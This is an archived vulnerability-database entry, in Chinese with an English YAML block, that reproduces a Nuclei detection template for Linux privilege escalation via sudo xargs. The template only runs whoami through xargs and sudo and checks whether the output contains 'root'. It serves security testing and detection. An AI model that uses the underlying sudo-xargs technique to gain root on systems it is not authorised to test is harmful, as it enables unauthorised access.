---
title: 'privesc-xargs: Xargs - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xargs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-xargs.yaml
biupoc_url: https://poc.biu.life/ti/MFUlD-haz4JDTXGIm7qeTmOtJ-GhWHNHsUWDQUT8KfGUT7Gp1vbzbYlqKKUrManmK2rGo1DO06TGmXyKO4k2
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-xargs.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.bashpi.org/?page_id=940
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
---

# privesc-xargs: Xargs - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MFUlD-haz4JDTXGIm7qeTmOtJ-GhWHNHsUWDQUT8KfGUT7Gp1vbzbYlqKKUrManmK2rGo1DO06TGmXyKO4k2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xargs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

xargs is a command in Unix and Unix-like operating systems used to build and execute command lines from standard input.

## PoC

```yaml
id: privesc-xargs

info:
  name: Xargs - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    xargs is a command in Unix and Unix-like operating systems used to build and execute command lines from standard input.
  reference:
    - https://gtfobins.github.io/gtfobins/xargs/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,xargs,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      xargs -a /dev/null whoami

  - engine:
      - sh
      - bash
    source: |
      sudo xargs -a /dev/null whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100c686fd9a60e663198f4932f6e1fefce20cd8ded887c8950e6d6a9d14f793af700220430c5ee15fb84c8ff50eac9f301942fbea0c85def62bb6762fda01bc5999da0a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-xargs-xargs-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-xargs-xargs-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-xargs.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.bashpi.org/?page_id=940
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
